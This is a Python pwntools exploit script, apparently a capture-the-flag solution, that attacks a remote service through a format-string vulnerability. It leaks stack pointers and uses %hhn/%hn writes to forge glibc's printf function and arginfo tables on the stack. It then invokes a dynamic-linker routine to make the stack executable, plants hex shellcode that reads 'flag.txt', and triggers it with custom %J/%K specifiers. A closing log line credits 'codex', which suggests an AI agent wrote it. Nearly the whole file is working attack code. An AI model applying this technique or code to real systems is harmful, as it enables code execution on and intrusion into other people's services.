#!/usr/bin/env python3

from pwn import *
import re

HOST = sys.argv[1]
PORT = int(sys.argv[2])

LIBC_BASE = 0x1DE0B000
PRINTF_ARGINFO_TABLE_OFF = 0x611D90
PRINTF_FUNCTION_TABLE_OFF = 0x612D20
PRINTF_SAFE_CALLBACK = 0x11D38

LD_BASE = 0x15D57000
LD_CHANGE_STACK_PERM = LD_BASE + 0xBC20

ENV_TO_ARGINFO1_DELTA = 0x33B8
ENV_TO_ARGINFO2_DELTA = 0x3370

STACK_EXEC_LO = 0x15D52000
STACK_EXEC_HI = 0x15D54000
SHELLCODE_ADDR = 0x15D53400

FAKE_PRINTF_FUNCTION_TABLE = 0x15D50000
FAKE_PRINTF_ARGINFO_TABLE = 0x15D50100

ARGINFO_EXEC_START_OFF = 0x490
ARGINFO_EXEC_END_OFF = 0x498
ARGINFO_EXEC_FLAGS_OFF = 0x4A0

PTR_SLOT_OFFSET = 16
PTR_ARG_INDEX = 6
SYNC_MARKER = b"ACK"

SHELLCODE_HEX = (
    "2280100481d9ec58c40000040000c001e0feffff100100003400003cd2d8c0e100ddc011"
    "01c0c09102c0c091000000006035d5150024201e1101000480dc81110000000020010000"
    "1102000482d080910000000000ff000012900000200800c0040000500000000023400024"
    "d2d8c0618300c011180000400000000000d4141e12020024d3d8c061c0c083210038201e"
    "01100000400400c080000000000000001300001c02c8c1150083c0910182c09112900000"
    "200c00c0040000500000000023400024d1d8c0618100c011090000c000000000003c201e"
    "81010020e0c0812101100000400c00c01301001c00c0c1910182c0910281c09112900000"
    "200400c004000050000000009203000cd1d8c0e181c0c09100d4141e010000048081c011"
    "01100000200400c09200000c00c0c11182d0801100ff000012900000200800c004000050"
    "0000000012430004d3d8c061ebffff4f0038201e01100000200400c0666c61672e747874"
    "00"
)

io = None


def sync_run(payload):
    """Send one format-string line and then a marker line to synchronize output."""
    global io

    io.send(payload if payload.endswith(b"\n") else payload + b"\n")
    io.sendline(SYNC_MARKER)
    return io.recvuntil(SYNC_MARKER + b"\n", drop=True)


def leak_slot(idx):
    data = sync_run(f"%{idx}$pEND".encode())
    m = re.search(rb"(0x[0-9a-fA-F]+|\(nil\))END", data)
    if not m:
        raise ValueError(f"slot {idx} leak failed: {data!r}")
    return 0 if m.group(1) == b"(nil)" else int(m.group(1), 16)


def write_byte(addr, value):
    count = value if value else 256
    fmt = f"%1${count}c%{PTR_ARG_INDEX}$hhn".encode()
    payload = fmt.ljust(PTR_SLOT_OFFSET, b"A") + p64(addr)
    sync_run(payload)


def write_qword(addr, value):
    for i in range(8):
        write_byte(addr + i, (value >> (8 * i)) & 0xFF)


def write_hword(addr, value):
    count = value if value else 65536
    fmt = f"%{count}c%{PTR_ARG_INDEX}$hn".encode()
    payload = fmt.ljust(PTR_SLOT_OFFSET, b"A") + p64(addr)
    sync_run(payload)


def main():
    global io
    io = remote(HOST, PORT)

    env_ptr = leak_slot(47)
    aux_ptr = leak_slot(77)

    arginfo_global = LIBC_BASE + PRINTF_ARGINFO_TABLE_OFF
    function_global = LIBC_BASE + PRINTF_FUNCTION_TABLE_OFF

    arginfo1_addr = env_ptr - ENV_TO_ARGINFO1_DELTA
    arginfo2_addr = env_ptr - ENV_TO_ARGINFO2_DELTA

    log.debug(f"env_ptr @ {env_ptr:#x}")
    log.debug(f"aux_ptr @ {aux_ptr:#x}")
    log.debug(f"libc_base @ {LIBC_BASE:#x}")
    log.debug(f"arginfo_global @ {arginfo_global:#x}")
    log.debug(f"function_global @ {function_global:#x}")
    log.debug(f"arginfo1_addr @ {arginfo1_addr:#x}")
    log.debug(f"arginfo2_addr @ {arginfo2_addr:#x}")
    log.debug(f"shellcode_addr @ {SHELLCODE_ADDR:#x}")

    # The real callback tables live in libc. We first move them to a writable
    # stack region we fully control and fill the custom specifier slots there.
    for off in (ord("c") * 8, ord("n") * 8):
        write_qword(FAKE_PRINTF_FUNCTION_TABLE + off, 0)
    write_qword(FAKE_PRINTF_FUNCTION_TABLE + ord("J") * 8, PRINTF_SAFE_CALLBACK)
    write_qword(FAKE_PRINTF_FUNCTION_TABLE + ord("K") * 8, PRINTF_SAFE_CALLBACK)
    write_qword(FAKE_PRINTF_ARGINFO_TABLE + ord("J") * 8, LD_CHANGE_STACK_PERM)
    write_qword(FAKE_PRINTF_ARGINFO_TABLE + ord("K") * 8, SHELLCODE_ADDR)

    # %J arginfo callback receives a stack object. We prime its fields so the
    # dynamic linker helper flips our chosen stack range to executable.
    write_qword(arginfo1_addr + ARGINFO_EXEC_START_OFF, STACK_EXEC_LO)
    write_qword(arginfo1_addr + ARGINFO_EXEC_END_OFF, STACK_EXEC_HI)
    write_qword(arginfo1_addr + ARGINFO_EXEC_FLAGS_OFF, 0)

    for i, b in enumerate(bytes.fromhex(SHELLCODE_HEX)):
        write_byte(SHELLCODE_ADDR + i, b)

    # Repoint glibc's global tables to the fake copies we staged on the stack.
    write_hword(arginfo_global + 2, 0x15D5)
    write_hword(function_global + 2, 0x15D5)
    write_byte(arginfo_global + 1, 0x01)

    # %J makes the page executable. %K immediately executes the staged shellcode.
    io.send(b"%J%K\n")
    data = io.recvall(timeout=2)

    m = re.search(rb"[A-Za-z0-9_]+\{[^}]+\}", data)
    if m:
        log.success(f"pwn3d by codex @ {m.group().decode()}")
    else:
        log.error("no flag found :(")


if __name__ == "__main__":
    main()
